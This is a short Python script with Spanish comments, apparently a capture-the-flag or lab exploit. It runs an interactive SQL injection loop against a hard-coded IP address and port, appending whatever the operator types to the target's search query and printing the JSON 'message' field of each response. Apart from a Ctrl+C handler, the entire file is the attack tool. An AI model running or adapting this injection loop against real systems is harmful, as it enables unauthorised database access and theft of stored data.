#!/usr/bin/env python3

from pwn import *
from termcolor import colored
import requests
import signal
import sys
import json

def def_handler(sig, frame):
    print(colored(f"\n\n[!] Saliendo...\n", 'red'))
    sys.exit(1)

# Ctrl+C
signal.signal(signal.SIGINT, def_handler)

main_url = 'http://94.237.123.185:47032'

def exploit():
    
    # Nota: El input se concatena al final de 'test'
    sqli_url = main_url + '/search?query=test'
    
    while True:
    
        user_input = input("[~] > ")
        
        try:
            # Inyección ocurre aquí al concatenar user_input directamente en la URL
            r = requests.get(sqli_url + user_input)
            data = r.json()
            
            # Se asume que la respuesta vulnerable viene en el campo "message"
            print(json.dumps(data["message"], indent=4))
        
        except:
            pass

if __name__ == '__main__':

    exploit()
